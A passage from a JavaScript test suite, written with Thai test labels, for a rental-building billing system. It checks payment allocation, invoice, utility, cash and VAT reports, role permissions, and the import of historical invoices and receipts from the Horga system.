  insertRow_(SHEETS.FINANCE, { id: 'FIN-ORPHAN', date: '2026-10-12', year: 2026, month: 10, flow: 'รายรับ', kind: 'รายรับค่าเช่า', amount: 5, channel: 'เงินสด', note: 'RC202610999999 ห้อง 311' });
  const st2 = importAll_({ data: { sheets: { Finance: [] } }, mode: 'merge' });
  check('กู้คืนแล้วมีรายรับอ้างเลข RC ที่ไม่มีใบ → คำเตือนมีเลข RC นั้น', /RC202610999999/.test(st2['คำเตือนใบเสร็จ'] || ''), true);
  deleteRow_(SHEETS.FINANCE, findRow_(SHEETS.FINANCE, 'FIN-ORPHAN')._row);

  readRows_(SHEETS.BILL_PAYMENTS).forEach(r => { if (r.status === 'ยืนยันแล้ว') bs('billPay.cancel', { id: r.id, reason: 'ล้างทดสอบ' }); });
  updateRow_(SHEETS.BILL_INVOICES, findRow_(SHEETS.BILL_INVOICES, 'BI-E0001')._row, Object.assign({}, findRow_(SHEETS.BILL_INVOICES, 'BI-E0001'), { status: 'ยกเลิก' }));
  bs('billAccount.delete', { id: acc });
}
onCloudflare_ = _cfHost;

console.log('\n── 1g. รายงานสรุป: บิลค่าเช่า · ค่าน้ำ-ไฟ · เงินสดรายวัน · ภาษี ──');
onCloudflare_ = () => true;
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  saveUser_({ username: 'rptview', name: 'ผู้ดูรายงาน', role: 'ดูอย่างเดียว', password: 'TestPass#2026' }, 'ผู้ดูแล');
  const vwSes = api('auth.login', { username: 'rptview', password: 'TestPass#2026' }).data.session;
  const vs = (action, p) => api(action, Object.assign({ _session: vwSes }, p || {}));
  const edSes = api('auth.login', { username: 'invedit', password: 'TestPass#2026' }).data.session;
  const ed = (action, p) => api(action, Object.assign({ _session: edSes }, p || {}));
  const L = (key, kind, label, satang, extra) => Object.assign({ key, kind, label, detail: '', satang }, extra || {});
  const mk = (id, room, month, status, lines, o) => {
    const tot = lines.reduce((a, l) => a + l.satang, 0);
    return insertRow_(SHEETS.BILL_INVOICES, Object.assign({ id, month, room, tenant: 'ผู้เช่า ' + room, status, docNo: status === 'ร่าง' ? '' : 'INV' + month.replace('-', '') + id.slice(-6).replace(/\D/g, '').padStart(6, '0'),
      issueDate: month + '-01', dueDate: month + '-10', lines: JSON.stringify(lines), extras: '[]', note: '', subtotal: tot, roundAdjust: 0, total: tot,
      issuedBy: 'a', issuedAt: month + '-01T00:00:00.000Z', history: '[]', updatedAt: month + '-01T00:00:00.000Z' }, o || {}));
  };
  const mkPay = (id, room, payDate, amount, allocs, o) => insertRow_(SHEETS.BILL_PAYMENTS, Object.assign({
    id, status: 'ยืนยันแล้ว', docNo: 'RC' + payDate.slice(0, 4) + payDate.slice(5, 7) + id.replace(/\D/g, '').padStart(6, '0'), room, payer: 'ผู้เช่า ' + room, payDate, amount,
    channel: 'เงินสด', accountId: '', slipRef: '', slips: '', allocations: JSON.stringify(allocs), creditAdded: 0, replacesDocNo: '', financeId: '', note: '',
    confirmedBy: 'a', confirmedAt: payDate + 'T00:00:00.000Z', cancelReason: '', cancelledBy: '', cancelledAt: '', history: '[]', updatedAt: payDate + 'T00:00:00.000Z' }, o || {}));
  const sum = a => a.reduce((x, y) => x + y, 0);

  // ---- ฟังก์ชันแบ่งสัดส่วน (บริสุทธิ์) ----
  const A = billReportAllocate_;
  check('แบ่ง: จ่ายเต็ม = ตามน้ำหนักจริง', A(530000, [300000, 80000, 150000]), [300000, 80000, 150000]);
  const cases = [[1, [1, 1, 1]], [100, [1, 1, 1]], [7, [3, 3, 3]], [500, [333, 333, 334]], [12345, [999, 1, 7777, -500]], [1, [100000, 1]], [999, [2, 3, 5, 7, 11]]];
  check('แบ่ง: รวมเท่ายอดรับพอดีทุกกรณี (เศษสตางค์ · น้ำหนักติดลบ)', cases.map(c => sum(A(c[0], c[1]))), cases.map(c => c[0]));
  check('แบ่ง: ทุกส่วนเป็นจำนวนเต็ม', cases.every(c => A(c[0], c[1]).every(Number.isInteger)), true);
  check('แบ่ง 1 สตางค์ให้ 3 กลุ่มเท่ากัน → ตกกลุ่มแรก (เศษเท่ากันเรียงตามลำดับ)', A(1, [1, 1, 1]), [1, 0, 0]);
  check('แบ่ง: ไม่มีน้ำหนักบวก → null', [A(100, [0, 0]), A(100, [-5, 3]), A(100, [])], [null, null, null]);

  // ---- ข้อมูลทดสอบ ปี 2031 (ไม่ชนข้อมูลอื่น) ----
  insertRow_(SHEETS.BILL_SERVICES, { id: 'SV-g1', name: 'ค่าส่วนกลางทดสอบ', kind: 'ค่าบริการ', calc: 'เหมาต่อเดือน', parts: '[]', taxTag: 'ค่าบริการ', order: 1, active: true });
  insertRow_(SHEETS.BILL_SERVICES, { id: 'SV-g2', name: 'ส่วนลดทดสอบ', kind: 'ส่วนลด', calc: 'เหมาต่อเดือน', parts: '[]', taxTag: 'ค่าบริการ', order: 2, active: true });
  const linesA = [L('rent', 'rent', 'ค่าเช่าห้อง 111 เดือน มี.ค.', 300000), L('furniture', 'furniture', 'ค่าเฟอร์นิเจอร์ห้อง 111 เดือน มี.ค.', 50000),
    L('elec', 'elec', 'ค่าไฟฟ้า เดือน ก.พ.', 120000, { meter: { prev: 1, cur: 21, units: 20, months: 1 } }), L('water', 'water', 'ค่าน้ำประปา เดือน ก.พ.', 30000, { meter: { prev: 1, cur: 6, units: 5, months: 1 } }),
    L('svc-SV-g1', 'service', 'ค่าส่วนกลางทดสอบ', 40000), L('svc-SV-g2', 'discount', 'ส่วนลดทดสอบ', -10000)];
  mk('BI-g0001', '111', '2031-03', 'ออกแล้ว', linesA);                                              // 530000
  mk('BI-g0002', '112', '2031-03', 'ร่าง', linesA, { docNo: '' });
  mk('BI-g0003', '112', '2031-03', 'ยกเลิก', linesA);
  mk('BI-g0004', '112', '2031-03', 'ออกแล้ว', [L('rent', 'rent', 'ค่าเช่า', 250000), L('late', 'late', 'ค่าปรับชำระล่าช้า บิล X', 5000), L('extra-0', 'extra', 'ค่าซ่อมพิเศษ', 2000)]);   // 257000
  mk('BI-g0005', '111', '2031-04', 'ออกแล้ว', [L('rent', 'rent', 'ค่าเช่า', 333), L('furniture', 'furniture', 'ค่าเฟอร์', 334), L('elec', 'elec', 'ค่าไฟ', 333, { meter: { prev: 1, cur: 3, units: 2, months: 1 } })]);   // 1000
  mkPay('BP-g0001', '111', '2031-03-10', 530000, [{ invId: 'BI-g0001', docNo: 'x', month: '2031-03', satang: 530000 }]);
  mkPay('BP-g0002', '112', '2031-03-12', 100000, [{ invId: 'BI-g0004', docNo: 'x', month: '2031-03', satang: 100000 }]);
  mkPay('BP-g0003', '111', '2031-04-02', 500, [{ invId: 'BI-g0005', docNo: 'x', month: '2031-04', satang: 500 }]);
  mkPay('BP-g0004', '111', '2031-05-02', 99999, [{ invId: 'BI-g0001', docNo: 'x', month: '2031-03', satang: 99999 }], { status: 'ยกเลิก' });
  mkPay('BP-g0005', '111', '2030-12-30', 777, [{ invId: 'BI-g0005', docNo: 'x', month: '2031-04', satang: 777 }]);          // ปีก่อน ไม่นับ
  mkPay('BP-g0006', '112', '2031-07-05', 5000, [], { creditAdded: 5000 });
  mkPay('BP-g0007', '112', '2031-08-05', 1000, [{ invId: 'BI-g0003', docNo: 'x', month: '2031-03', satang: 1000 }], { status: 'รอตรวจ' });   // รอตรวจไม่นับ

  // ---- แท็บบิลค่าเช่า ----
  const iv = bs('billReport.invoices', { month: '2031-03' });
  check('billReport.invoices: ผู้ดูแลเรียกได้', iv.ok, true);
  const ivd = iv.data;
  check('บิลค่าเช่า: เฉพาะบิลที่ออกแล้ว (ร่าง/ยกเลิกไม่นับ) เรียงห้อง', ivd.rows.map(r => [r.room, r.docNo !== '', r.tenant]), [['111', true, 'ผู้เช่า 111'], ['112', true, 'ผู้เช่า 112']]);
  check('บิลค่าเช่า: คอลัมน์ตามรายการจริง (ไม่ติดเลขห้อง/เดือน) เรียงค่าเช่า→ค่าบริการ→เพิ่มเอง→ค่าปรับ', ivd.columns.map(c => c.label),
    ['ค่าเช่าห้อง', 'ค่าเฟอร์นิเจอร์', 'ค่าไฟฟ้า', 'ค่าน้ำประปา', 'ค่าส่วนกลางทดสอบ', 'ส่วนลดทดสอบ', 'ค่าใช้จ่ายเพิ่ม', 'ค่าปรับชำระล่าช้า']);
  check('บิลค่าเช่า: ยอดรวมท้ายตาราง = ผลรวมบิล 530000 + 257000', [ivd.totals.total, sum(ivd.rows.map(r => r.total))], [787000, 787000]);
  check('บิลค่าเช่า: ผลรวมคอลัมน์ = ยอดรวม (ไม่มีเศษปัด)', sum(Object.keys(ivd.totals.cells).map(k => ivd.totals.cells[k])), 787000);
  check('บิลค่าเช่า: รับแล้ว/ค้าง (ใบเสร็จที่ยกเลิก/รอตรวจไม่นับ)', [ivd.totals.paid, ivd.totals.due, ivd.rows.map(r => r.due)], [630000, 157000, [0, 157000]]);
  check('บิลค่าเช่า: เดือนไม่มีบิล → empty', bs('billReport.invoices', { month: '2031-09' }).data.empty, true);
  check('บิลค่าเช่า: เดือนผิดรูปแบบ → ปฏิเสธ', bs('billReport.invoices', { month: '2031-13' }).ok, false);

  // ---- แท็บค่าน้ำ-ค่าไฟ ----
  insertRow_(SHEETS.BILL_UTILITIES, { id: 'BU-g1', month: '2031-02', kind: 'ไฟ', total: 1000, units: 20 });
  insertRow_(SHEETS.BILL_UTILITIES, { id: 'BU-g2', month: '2031-02', kind: 'น้ำ', total: 400, units: 5 });
  const ut = bs('billReport.utility', { month: '2031-04' }).data;
  const U = m => ut.months.filter(x => x.month === m)[0];
  check('ค่าน้ำ-ไฟ: 12 เดือนย้อนหลังถึงเดือนใช้งานล่าสุด', [ut.months.length, ut.months[0].month, ut.months[11].month], [12, '2030-05', '2031-04']);
  check('ค่าน้ำ-ไฟ: บิลเดือน มี.ค. = ค่าไฟ/น้ำของเดือนใช้งาน ก.พ. (กติกา 1c) — เก็บ 1,200 เทียบบิลจริง 1,000 → เกิน', [U('2031-02').elec.collected, U('2031-02').elec.bill, U('2031-02').elec.diff, U('2031-02').elec.state, U('2031-02').elec.units], [120000, 100000, -20000, 'over', 20]);
  check('ค่าน้ำ-ไฟ: ค่าน้ำ 300 ไม่เกินบิลจริง 400 → ok', [U('2031-02').water.collected, U('2031-02').water.bill, U('2031-02').water.state], [30000, 40000, 'ok']);
  check('ค่าน้ำ-ไฟ: ไม่ได้ใส่ผลรวมของเดือนใช้งานผิดเดือน (มี.ค. ใช้งานมีบิลเดือน เม.ย. แต่ไม่มีบิลการไฟฟ้า → ป้ายยังไม่กรอก)', [U('2031-03').elec.collected, U('2031-03').elec.state, U('2031-03').water.state], [333, 'nobill', 'none']);
  check('ค่าน้ำ-ไฟ: เดือนไม่มีทั้งบิลและยอดเก็บ → none', U('2031-01').elec.state, 'none');
  const wc = billWaterCheck_('2031-02');
  check('ค่าน้ำ-ไฟ: ตรงกับกติกาเทียบบิลน้ำของ 1a (ใช้เกณฑ์ > เหมือนกัน)', [U('2031-02').water.bill, wc.billSatang], [40000, 40000]);

  // ---- แท็บเงินสดรายวัน ----
  const cashM = '2026-02';
  const baseCash = bs('billReport.cash', { month: cashM }).data;
  saveFinance_({ date: '2026-02-03', flow: 'รายรับ', kind: 'รายรับอื่น ๆ', amount: 100, channel: 'เงินสด', note: 'ทดสอบรับ g1' });
  saveFinance_({ date: '2026-02-03', flow: 'รายจ่าย', kind: 'ค่าไฟฟ้า', amount: 30.5, channel: 'เงินสด', note: 'ทดสอบจ่าย g1' });
  saveFinance_({ date: '2026-02-05', flow: 'รายจ่าย', kind: 'ค่าน้ำประปา', amount: 10, channel: 'เงินสด', note: 'ทดสอบจ่าย g2' });
  const rcg = bs('billPay.record', { room: '111', payDate: '2026-02-14', amount: 12345, channel: 'เงินสด', confirm: true });
  const c1 = bs('billReport.cash', { month: cashM }).data;
  const mine = c1.days.reduce((a, d) => a.concat(d.items), []).filter(i => /g1|g2/.test(i.desc) || i.desc.indexOf(rcg.data.payment.docNo) >= 0);
  check('เงินสด: รายการของเดือนเรียงวัน รับ/จ่ายถูกช่อง (สตางค์)', mine.map(i => [i.date, i.inSatang, i.outSatang]), [['2026-02-03', 10000, 0], ['2026-02-03', 0, 3050], ['2026-02-05', 0, 1000], ['2026-02-14', 12345, 0]]);
  check('เงินสด: ใบเสร็จ 1e นับครั้งเดียว (1 รายการต่อเลข RC) ไม่ซ้ำกับ BillPayments', c1.days.reduce((a, d) => a.concat(d.items), []).filter(i => i.desc.indexOf(rcg.data.payment.docNo) >= 0).length, 1);
  check('เงินสด: ยอดรวมรับ/จ่ายเพิ่มตามที่กรอก + คงเหลือสะสม', [c1.totalIn - baseCash.totalIn, c1.totalOut - baseCash.totalOut, c1.balance - baseCash.balance], [22345, 4050, 18295]);
  check('เงินสด: คงเหลือสะสมท้ายรายการ = รวมรับ − รวมจ่าย', [c1.days[c1.days.length - 1].items.slice(-1)[0].balance, c1.totalIn - c1.totalOut], [c1.balance, c1.balance]);
  bs('billPay.cancel', { id: rcg.data.payment.id, reason: 'ทดสอบรายงานเงินสด' });
  const c2 = bs('billReport.cash', { month: cashM }).data;
  check('เงินสด: ยกเลิกใบเสร็จแล้วไม่ถูกนับ', [c2.days.reduce((a, d) => a.concat(d.items), []).some(i => i.desc.indexOf(rcg.data.payment.docNo) >= 0), c2.totalIn - baseCash.totalIn], [false, 10000]);
  const finId = rcg.data.payment.financeId || readRows_(SHEETS.BILL_PAYMENTS).filter(r => r.id === rcg.data.payment.id)[0].financeId;
  const orphan = insertRow_(SHEETS.FINANCE, { id: finId, date: '2026-02-20', year: 2026, month: 2, flow: 'รายรับ', kind: 'รายรับค่าเช่า', amount: 123.45, channel: 'เงินสด', note: rcg.data.payment.docNo + ' ห้อง 111', updatedAt: '2026-02-20' });
  const hand = saveFinance_({ date: '2026-02-21', flow: 'รายรับ', kind: 'รายรับอื่น ๆ', amount: 50, channel: 'เงินสด', note: rcg.data.payment.docNo + ' พิมพ์เอง' });
  const hand2 = saveFinance_({ date: '2026-02-22', flow: 'รายรับ', kind: 'รายรับค่าเช่า', amount: 70, channel: 'เงินสด', note: rcg.data.payment.docNo + ' พิมพ์เองรายรับค่าเช่า' });
  const c3 = bs('billReport.cash', { month: cashM }).data;
  check('เงินสด: แถว Finance ที่รหัสตรงกับ financeId ของใบที่ยกเลิก (ตกค้าง) ไม่นับ และนับจำนวนที่ข้าม', [c3.skippedCancelled, c3.totalIn - baseCash.totalIn], [1, 10000 + 5000 + 7000]);
  check('เงินสด: รายรับที่พิมพ์เองโดยหมายเหตุขึ้นต้นเลข RC ของใบที่ยกเลิก (รหัสไม่ตรง) ไม่ถูกข้าม', c3.days.reduce((a, d) => a.concat(d.items), []).filter(i => /พิมพ์เอง/.test(i.desc)).length, 2);
  [orphan.id, hand.id, hand2.id].forEach(id => deleteFinance_(id));
  check('เงินสด: หัวรายงานมีชื่อผู้ประกอบการ/เลขผู้เสียภาษี + หมายเหตุเก็บ 5 ปี', [typeof c3.head.name, 'taxId' in c3.head, /5 ปี/.test(c3.keepNote)], ['string', true, true]);
  check('เงินสด: เดือนไม่มีรายการ → empty', bs('billReport.cash', { month: '2031-11' }).data.empty, true);

  // ---- แท็บภาษี ----
  const tx = bs('billReport.tax', { year: '2031' }).data;
  const g = (m, name) => tx.months[m - 1].groups[name] || 0;
  check('ภาษี: จ่ายเต็ม (มี.ค. ห้อง 111) แยกตามบรรทัดจริง ค่าห้อง=ยกเว้น VAT · เฟอร์ฯ+ค่าบริการ−ส่วนลด=ค่าบริการ · น้ำ-ไฟ=สาธารณูปโภค',
    [g(3, 'ยกเว้น VAT'), g(3, 'ค่าบริการ'), g(3, 'ค่าสาธารณูปโภค')], [300000 + A(100000, [250000, 5000, 2000])[0], 80000, 150000]);
  check('ภาษี: ห้อง 112 จ่ายบางส่วน 1,000 จากบิล 2,570 แบ่งตามสัดส่วน ค่าปรับ/ไม่ระบุป้ายแยกกลุ่ม · รวมเท่ายอดรับ', [g(3, 'ค่าปรับชำระล่าช้า'), g(3, 'ไม่ระบุป้าย'), tx.months[2].total], [Math.round(100000 * 5000 / 257000), Math.round(100000 * 2000 / 257000), 630000]);
  check('ภาษี: รวมต่อเดือน = ยอดรับของใบเสร็จที่ยืนยัน (ยกเลิก/รอตรวจ/ต่างปีไม่นับ)', [tx.months[2].total, tx.months[3].total, tx.months[4].total, tx.months[7].total], [630000, 500, 0, 0]);
  check('ภาษี: แบ่งบางส่วน 5 สตางค์ของบิล 1000 (333/334/333) รวมเท่ายอดรับพอดี', sum(tx.groups.map(n => g(4, n))), 500);
  check('ภาษี: เครดิตที่รับล่วงหน้าแยกกลุ่ม แต่นับเข้าเกณฑ์ VAT ไว้ก่อน (ก.ค.)', [g(7, 'เครดิต/เงินรับล่วงหน้า'), tx.months[6].vat], [5000, 5000]);
  check('ภาษี: ครึ่งปี ม.ค.–มิ.ย. และทั้งปี', [tx.half.total, tx.full.total, tx.half.total - tx.months[0].total - tx.months[1].total - tx.months[2].total - tx.months[3].total - tx.months[4].total - tx.months[5].total], [630500, 635500, 0]);
  check('ภาษี: ยอดนับเข้าเกณฑ์ VAT = ค่าบริการ+สาธารณูปโภค + เครดิตรับล่วงหน้า (ไม่รวมยกเว้น/ค่าปรับ/ไม่ระบุป้าย)', tx.vat.counted, tx.full.groups['ค่าบริการ'] + tx.full.groups['ค่าสาธารณูปโภค'] + tx.full.groups['เครดิต/เงินรับล่วงหน้า']);
  check('ภาษี: เตือนยอดไม่ระบุป้าย', tx.warnings.length, 1);
  check('ภาษี: เกณฑ์เริ่มต้น 1,800,000 บาท จากค่าตั้ง · แถบเขียว', [tx.vat.thresholdSatang, tx.vat.level], [180000000, 'ok']);
  const setThr = v => bs('billBuilding.save', { values: { bill_vat_threshold: v } });
  const levelFor = v => { setThr(v); return bs('billReport.tax', { year: '2031' }).data.vat; };
  const cnt = tx.vat.counted;                                            // สตางค์
  check('ภาษี: เกณฑ์แก้ได้ — ≥100% แดง · ≥80% เหลือง · ต่ำกว่าเขียว', [levelFor(String(cnt / 100 - 1)).level, levelFor(String(Math.floor(cnt / 100 / 0.9))).level, levelFor(String(cnt / 100 * 2)).level], ['over', 'warn', 'ok']);
  check('ภาษี: เกินเกณฑ์มีข้อความต้องจด VAT ภายใน 30 วัน', /30 วัน/.test(levelFor(String(cnt / 100 - 1)).message), true);
  check('เกณฑ์ VAT: ค่าติดลบ/ไม่ใช่ตัวเลข → ปฏิเสธ', [setThr('-5').ok, setThr('abc').ok], [false, false]);
  setThr('1800000');
  check('ภาษี: ปีไม่มีข้อมูล → empty', bs('billReport.tax', { year: '2040' }).data.empty, true);
  check('ภาษี: ปีผิดรูปแบบ → ปฏิเสธ', bs('billReport.tax', { year: '31' }).ok, false);

  // ---- สิทธิ์ + อ่านอย่างเดียว ----
  const names = ['billReport.invoices', 'billReport.utility', 'billReport.cash', 'billReport.tax'];
  check('รายงาน: เฉพาะผู้ดูแล — แก้ไขได้/ดูอย่างเดียวถูกปฏิเสธ ทั้ง 4 คำสั่ง', [names.map(n => ed(n, { month: '2031-03', year: '2031' }).ok), names.map(n => vs(n, { month: '2031-03', year: '2031' }).ok), names.map(n => ADMIN_ONLY_ACTIONS.test(n))],
    [[false, false, false, false], [false, false, false, false], [true, true, true, true]]);
  check('รายงาน: ไม่ใช่คำสั่งเขียน', names.map(n => WRITE_ACTIONS.test(n) || MUTATING_ACTIONS.test(n)), [false, false, false, false]);
  const snap = JSON.stringify([readRows_(SHEETS.BILL_INVOICES), readRows_(SHEETS.BILL_PAYMENTS), readRows_(SHEETS.FINANCE)]);
  names.forEach(n => bs(n, { month: '2031-03', year: '2031' }));
  check('รายงาน: อ่านอย่างเดียว ไม่เขียนข้อมูล', JSON.stringify([readRows_(SHEETS.BILL_INVOICES), readRows_(SHEETS.BILL_PAYMENTS), readRows_(SHEETS.FINANCE)]) === snap, true);
}
onCloudflare_ = _cfHost;

console.log('\n── 1f-1. นำเข้าประวัติ Horga: ใบแจ้งหนี้/ใบเสร็จ · เลขเอกสารต่อจาก Horga ──');
onCloudflare_ = () => true;
{
  const hs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const edS = api('auth.login', { username: 'invedit', password: 'TestPass#2026' }).data.session;
  const he = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vwS = api('auth.login', { username: 'rptview', password: 'TestPass#2026' }).data.session;
  const hv = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  const inv = (docNo, o) => Object.assign({ docNo, date: '2032-05-03', room: '111', customer: 'ผู้เช่าทดสอบ', lines: [{ label: 'ค่าเช่าห้อง', satang: 350000 }, { label: 'ส่วนลด', satang: -10000 }],
    totalSatang: 340000, vatSatang: 0, netSatang: 340000, horgaStatus: 'ค้างชำระ', elecPrev: '100.5', elecCur: '120.25' }, o || {});
  const rec = (docNo, o) => Object.assign({ docNo, date: '2032-05-04', room: '111', customer: 'ผู้เช่าทดสอบ', lines: [{ label: 'รับชำระเงิน', satang: 340000 }],
    totalSatang: 340000, vatSatang: 0, netSatang: 340000, horgaStatus: 'ชำระเงินแล้ว' }, o || {});
  setSetting_('bill_inv_horga_last', ''); setSetting_('bill_rc_horga_last', '');

  // ---- นำเข้า + นำเข้าซ้ำ ----
  const batch = [inv('INV203205000007'), inv('INV202512000003', { horgaStatus: 'ค้างชำระ', date: '2025-12-03' }), inv('INV203205000002', { horgaStatus: 'แก้ไขบิล' })];
  const r1 = hs('horga.import', { kind: 'invoices', rows: batch });
  check('นำเข้าใบแจ้งหนี้ครั้งแรก: เพิ่ม 3', [r1.ok, r1.data.added, r1.data.updated, r1.data.unchanged, r1.data.skipped.length], [true, 3, 0, 0, 0]);
  const stored = readRows_(SHEETS.HORGA_INVOICES).filter(r => r.docNo === 'INV203205000007')[0];
  check('เก็บถูกต้อง: เดือนจากเลขเอกสาร · สตางค์ · รายการ JSON · เลขมิเตอร์เป็นข้อความ', [stored.month, stored.totalSatang, JSON.parse(stored.lines), stored.elecPrev, stored.elecCur, stored.importedBy], ['2032-05', 340000, batch[0].lines, '100.5', '120.25', '']);
  const snap1 = JSON.stringify(readRows_(SHEETS.HORGA_INVOICES).map(r => { const c = Object.assign({}, r); delete c._row; return c; }));
  const r2 = hs('horga.import', { kind: 'invoices', rows: batch });
  check('นำเข้าซ้ำ: ไม่เปลี่ยน 3 · ไม่เพิ่ม', [r2.data.added, r2.data.updated, r2.data.unchanged], [0, 0, 3]);
  check('นำเข้าซ้ำ: ข้อมูลในตารางเหมือนเดิมทุกช่อง (รวมเวลานำเข้า)', JSON.stringify(readRows_(SHEETS.HORGA_INVOICES).map(r => { const c = Object.assign({}, r); delete c._row; return c; })), snap1);
  const r3 = hs('horga.import', { kind: 'invoices', rows: [inv('INV203205000007', { horgaStatus: 'ชำระเงินแล้ว' }), inv('INV203205000009')] });
  check('นำเข้าซ้ำแต่สถานะเปลี่ยน: อัปเดต 1 · เพิ่ม 1 · ไม่ลบแถวที่ไม่อยู่ในไฟล์', [r3.data.added, r3.data.updated, readRows_(SHEETS.HORGA_INVOICES).filter(r => r.docNo === 'INV203205000007')[0].horgaStatus, readRows_(SHEETS.HORGA_INVOICES).length], [1, 1, 'ชำระเงินแล้ว', 4]);

  // ---- แถวเสีย ข้ามทีละแถว ไม่ล้มทั้งชุด ----
  const bad = [inv('INV20320500001'), inv('RC203205000010'), inv('INV203213000001'), inv('INV203205000011', { date: '3/5/2032' }), inv('INV203205000012', { date: '2032-02-31' }),
    inv('INV203205000013', { totalSatang: 100.5 }), inv('INV203205000014', { netSatang: '100' }), inv('INV203205000015', { lines: 'x' }), inv('INV203205000016', { lines: [{ label: 'a', satang: 1.5 }] }),
    inv('INV203205000017', { lines: [{ label: '', satang: 1 }] }), inv('INV203205000018', { room: '  ' }), null, inv('INV203205000019')];
  const rb = hs('horga.import', { kind: 'invoices', rows: bad });
  check('แถวเสียถูกข้ามพร้อมเหตุผล · แถวดีผ่าน', [rb.ok, rb.data.added, rb.data.skipped.length, rb.data.skipped.every(s => s.key && s.reason)], [true, 1, 12, true]);
  check('แถวที่ข้ามไม่ถูกเขียน', readRows_(SHEETS.HORGA_INVOICES).filter(r => r.docNo === 'INV203205000013').length, 0);
  check('ใบเสร็จส่งเข้าชนิดใบแจ้งหนี้ ไม่ได้ (คำนำหน้าไม่ตรงชนิด)', hs('horga.import', { kind: 'receipts', rows: [rec('INV203205000030')] }).data.skipped.length, 1);
  check('เกิน 300 แถว → ปฏิเสธทั้งชุด', hs('horga.import', { kind: 'invoices', rows: new Array(301).fill(inv('INV203205000020')) }).ok, false);
  check('ชนิดที่ยังไม่รองรับ/ไม่รู้จัก → ปฏิเสธ', [hs('horga.import', { kind: 'tenants', rows: [] }).ok, hs('horga.import', { kind: 'zzz', rows: [] }).ok, hs('horga.import', { kind: 'invoices' }).ok], [false, false, false]);

  // ---- ใบเสร็จ ----
  const rr = hs('horga.import', { kind: 'receipts', rows: [rec('RC203205000003'), rec('RD203205000009', { lines: [{ label: 'เงินประกัน', satang: 350000 }], totalSatang: 350000, netSatang: 350000 }), rec('RC203205000004', { horgaStatus: 'ยกเลิกการชำระเงิน' }), rec('RB203205000001')] });
  check('นำเข้าใบเสร็จ: เพิ่ม 4 · prefix ถูก', [rr.data.added, readRows_(SHEETS.HORGA_RECEIPTS).map(r => r.prefix).sort()], [4, ['RB', 'RC', 'RC', 'RD']]);
  check('นำเข้าใบเสร็จซ้ำ → ไม่เปลี่ยน 4', hs('horga.import', { kind: 'receipts', rows: [rec('RC203205000003'), rec('RB203205000001')] }).data.unchanged, 2);

  // ---- เลขชนกับที่ระบบใหม่ออกแล้ว ----
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-h0001', month: '2032-06', room: '112', tenant: 'x', status: 'ออกแล้ว', docNo: 'INV203206000050', issueDate: '2032-06-01', dueDate: '2032-06-10', lines: '[]', extras: '[]', note: '', subtotal: 0, roundAdjust: 0, total: 0, issuedBy: 'a', issuedAt: '2032-06-01T00:00:00.000Z', history: '[]', updatedAt: '2032-06-01T00:00:00.000Z' });
  insertRow_(SHEETS.BILL_PAYMENTS, { id: 'BP-h0001', status: 'ยืนยันแล้ว', docNo: 'RC203206000040', room: '112', payer: 'x', payDate: '2032-06-02', amount: 100, channel: 'เงินสด', allocations: '[]', creditAdded: 0, confirmedBy: 'a', confirmedAt: '2032-06-02T00:00:00.000Z', history: '[]', updatedAt: '2032-06-02T00:00:00.000Z' });
  const cI = hs('horga.import', { kind: 'invoices', rows: [inv('INV203206000050', { date: '2032-06-01' })] }).data;
  const cR = hs('horga.import', { kind: 'receipts', rows: [rec('RC203206000040', { date: '2032-06-02' }), rec('RD203206000040', { date: '2032-06-02' })] }).data;
  check('INV ชนกับบิลระบบใหม่ → ข้ามพร้อมเตือน ไม่เขียน', [cI.added, cI.skipped[0].reason, readRows_(SHEETS.HORGA_INVOICES).filter(r => r.docNo === 'INV203206000050').length], [0, 'เลขนี้ระบบใหม่ออกไปแล้ว', 0]);
  check('RC ชนกับใบเสร็จระบบใหม่ → ข้าม · RD เลขลำดับเดียวกันไม่ชน (คนละคำนำหน้า) → เพิ่ม', [cR.added, cR.skipped.map(s => s.key)], [1, ['RC203206000040']]);
  check('เลขที่ชนไม่ดัน high-water ของเดือนนั้น', [billInvHwGet_('2032-06'), billRcHwGet_('2032-06')], [0, 0]);

  // ---- เลขถัดไป + high-water ----
  check('high-water ใบแจ้งหนี้ขึ้นเป็นเลขสูงสุดรายเดือน (ก.ค. 2032-05 = 9 · ธ.ค. 2025 = 3)', [billInvHwGet_('2032-05'), billInvHwGet_('2025-12')], [19, 3]);
  check('high-water ใบเสร็จนับเฉพาะ RC (RD/RB ไม่ดัน)', [billRcHwGet_('2032-05'), billRcHwGet_('2032-06')], [4, 0]);
  PropertiesService.getScriptProperties().deleteProperty(billInvHwKey_('2032-05')); PropertiesService.getScriptProperties().deleteProperty(billRcHwKey_('2032-05'));
  check('เลขใบแจ้งหนี้ถัดไปข้ามเลข Horga (แม้ไม่มี high-water)', [billInvNextNo_('2032-05'), billInvNextNo_('2025-12'), billInvNextNo_('2032-07')], ['INV203205000020', 'INV202512000004', 'INV203207000001']);
  check('เลขใบเสร็จถัดไปข้ามเลข RC ของ Horga เท่านั้น (RD/RB ไม่นับ)', [billRcNextNo_('2032-05'), billRcNextNo_('2032-07')], ['RC203205000005', 'RC203207000001']);

  // ---- สรุป + ตั้งเลขเอกสารต่อจาก Horga ----
  const sm = hs('horga.summary').data;
  check('summary: จำนวน · ช่วงเดือน · เลขสูงสุด', [sm.invoices.count, sm.invoices.minMonth, sm.invoices.maxMonth, sm.invoices.maxDocNo, sm.receipts.maxRcDocNo], [5, '2025-12', '2032-05', 'INV203205000019', 'RC203205000004']);
  check('summary: ค่าเสนอ = เลขสูงสุด · ค่าปัจจุบันว่าง', [sm.seeds.inv, sm.seeds.rc], [{ current: '', suggested: 'INV203205000019', needsApply: true }, { current: '', suggested: 'RC203205000004', needsApply: true }]);
  check('applyDocSeeds: ค่าที่ส่งไม่ตรงที่คำนวณใหม่ → ปฏิเสธ ไม่เขียน', [hs('horga.applyDocSeeds', { inv: 'INV203205000018', rc: 'RC203205000004' }).ok, billBuildingValues_().bill_inv_horga_last], [false, '']);
  check('applyDocSeeds: ไม่ส่งอะไร → ปฏิเสธ', hs('horga.applyDocSeeds', {}).ok, false);
  const ap = hs('horga.applyDocSeeds', { inv: sm.seeds.inv.suggested, rc: sm.seeds.rc.suggested });
